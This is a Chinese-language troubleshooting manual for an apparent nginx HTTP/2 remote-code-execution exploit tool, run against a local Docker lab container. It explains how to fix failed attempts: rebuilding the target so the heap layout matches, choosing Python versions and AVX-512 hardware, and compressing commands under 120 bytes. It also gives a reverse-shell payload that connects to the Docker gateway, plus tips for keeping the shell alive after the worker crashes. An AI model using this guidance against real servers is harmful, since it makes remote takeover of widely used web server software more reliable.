# 失败模式与排查手册（全部为实测踩坑）

## 1. 利用阶段

### 1.0 ★ 每次尝试都必须重建靶标（最常见的失败原因）
现象（两者常同时出现）：
```
ERROR exploit failed after 99.50s: disclosure matches 0 target profiles; ... leak ambiguous leak: 0 candidates
ERROR exploit failed after 103.04s: address disclosure has 0 complete frame chains
ERROR exploit failed after 0.00s: [Errno 111] Connection refused
```
原因：
1. **堆被污染**：只要利用前对 worker 发过任何 HTTP 请求（包括部署脚本的健康检查 `curl`），golden profile 的偏移就失配 → `leak ambiguous` / `0 complete frame chains`。
2. **靶标被打挂**：失败尝试会触发 `double free or corruption (!prev)`，nginx master 随之退出（容器日志可见 `worker process N exited on signal 6`），此后所有尝试都是 `Connection refused`，且**0.00s** 就失败。

正确做法（两者等价，任选其一）：
```bash
# 方式 A：交给脚本自动重建（推荐）
python3 nginx2pwn.py -u https://127.0.0.1:19445/ --cmd "id" --rebuild

# 方式 B：手动重建后立刻利用
VERIFY=0 bash scripts/10-setup-target.sh
python3 nginx2pwn.py -u https://127.0.0.1:19445/ --cmd "id"
```
> 记住顺序：**先重建（VERIFY=0）→ 立刻利用**。中间不要 `curl`、不要 `bash scripts/10-setup-target.sh`（默认 `VERIFY=1` 会探测）。

### 1.1 `auxiliary pin N failed` → 利用失败
```
[!] auxiliary pin 15 failed
```
- **原因**：堆布局是概率性的。profile 的分配时序与目标进程实际堆状态不完全对齐（受 ASLR、worker 已处理请求数、CPU 家族影响）。
- **处置**：**重建容器**后重试；本工具包默认重试 4 次。实测约 3/4 首次命中、1/4 需要 2–3 次。
- **注意**：不要在同一容器上连续重试而不重启，命中率会显著下降。

### 1.1b `disclosure matches 0 target profiles; leak ambiguous: 0 candidates`
- **原因 A（实测）**：**Python 解释器版本不对**。同一靶标下 `3.13.12` 稳定命中，`3.14.7` 出现该报错 —— TLS 记录组装时序差异导致越界读回的内容与 profile 期望偏移失配。
  - 处置：venv 用 **3.13/3.12/3.11**（`scripts/20-exploit.sh` 已自动优先选择）；确认 `.venv/bin/python -V`。
- **原因 B（实测，更常见）**：**利用前向 worker 发过 HTTP 请求**。健康检查 `curl` 会让 worker 处理请求并改变堆布局，与 golden profile 失配，连续多次都会失败。
  - 处置：利用前用 `VERIFY=0 bash scripts/10-setup-target.sh` **重建容器**（不探测），再立刻发起利用。`20/30` 脚本已内置。

### 1.1c `B free synchronization failed`
- **原因**：越界读已成功、ASLR 已解除，但目标堆的 B（buddy）空闲链未按预期时序收敛 —— 堆布局概率性失败。
- **处置**：重建容器重试。实测重试 2–3 次可过。

### 1.2 `payload dispatched` 但 marker 不存在
- **原因**：派发成功 ≠ 执行成功；函数指针覆盖可能落到无效目标，或 `system()` 参数被截断。
- **处置**：查容器 error.log 是否有 `worker process N exited on signal 11`；换命令重试（命令要短，见 1.4）。

### 1.3 反向 shell 不回连
| 现象 | 原因 | 处置 |
|---|---|---|
| 监听端一直 waiting | 载荷写成了 `127.0.0.1` | 容器内 `127.0.0.1` 是**容器自身**，必须用 docker bridge 网关（`docker network inspect bridge` 的 Gateway，通常 `172.17.0.1`） |
| `Errno 98 address already in use` | 上一轮监听进程未退出，占用端口 | 起监听前 `pkill -f shell 接收端`；或用不同端口 |
| 回连后立刻断开 | worker 在派发后崩溃，子进程随之退出 | 尽快在 shell 里派生 detached shell（`setsid bash -c '...' &`）再操作 |

### 1.4 `--cmd` 长度超限
- profile 限制 **120 字节**。超限会直接报错或静默失败。
- 处置：压缩载荷，如 `bash -c 'bash -i >& /dev/tcp/172.17.0.1/4488 0>&1'`（50B）。
- 若必须执行长命令：分块 `printf ... >> /tmp/x` 拼装（每块 ≤110B），**代价是每块一次完整利用（~2 分钟且概率性）**，成功率随块数下降。

### 1.5 `manifest unknown` / 镜像版本不对
- **原因**：`nginx:1.31.8` 这类 tag 会随新版本漂移（1.31.9 发布后会重打 tag）。
- **处置**：**必须用 digest**：`nginx@sha256:5ab5b0b0...`。用 `docker image inspect ... --format '{{index .RepoDigests 0}}'` 核对。

---

## 2. 靶标部署阶段

### 2.1 `nginx: [emerg] "daemon" directive is duplicate`
```
nginx: [emerg] "daemon" directive is duplicate in /etc/nginx/nginx.conf:9
```
- **原因**：配置里写了顶层 `daemon on;`，而官方镜像 entrypoint 固定传 `-g "daemon off;"`，两者合并解析即重复。
- **处置**：配置里**删掉** `daemon on;`（本工具包 `conf/nginx.conf` 已不含该行）。
- 备注：这不是本工具包引入的问题；某些第三方 lab 仓库的 compose 就踩了这个坑，直接 `docker compose up` 起不来。

### 2.2 `curl: (7) Failed to connect`
- 检查 `docker ps` 是否 Up、端口映射是否为 `127.0.0.1:19445->443`。
- 容器内 `nginx -t` 是否通过；证书是否生成（entrypoint 里 `openssl req` 失败会导致 nginx 起不来）。

### 2.3 HTTP/2 协商失败
- 确认配置含 `listen 443 ssl;` + `http2 on;`（nginx ≥1.25 用新语法，老语法 `listen ... http2` 已弃用）。
- `curl -sk --http2 -D- -o /dev/null https://127.0.0.1:19445/index.html` 应返回 `HTTP/2 200`。

---

## 3. 环境/工具链

### 3.1 CPU 无 AVX-512
- 现象：任何次数都失败，或 `auxiliary pin` 稳定失败。
- 原因：profile 依赖 glibc 的 EVEX（AVX-512）拷贝实现时的 slab 时序。
- 处置：换 AVX-512 机器（Intel Skylake-SP+ / AMD Zen4+），否则只能跑 `--quick` 的 oracle 差异（不产生 RCE）。

### 3.2 Python 版本/依赖
- 利用实现要求 CPython ≥3.10；用 venv 隔离，依赖按 `tools/requirements.txt` 固定版本安装。
- 崩溃触发器（`simple-trigger-poc.py`）另有要求：**CPython 3.10 + 链接 OpenSSL 3**，与 RCE 客户端不同，别混淆。

---

## 4. 快速自检命令

```bash
# 靶标活着吗
curl -sk --http2 -D- -o /dev/null https://127.0.0.1:19445/index.html | head -1

# worker 是谁
docker exec rapid7-nginx-h2-default sh -c "ps -eo user,args | grep 'nginx: worker' | head -2"

# 有没有崩溃
docker logs rapid7-nginx-h2-default 2>&1 | grep -E "exited on signal|segfault" | tail -3

# 端口被谁占用
ss -ltnp | grep 19445
```
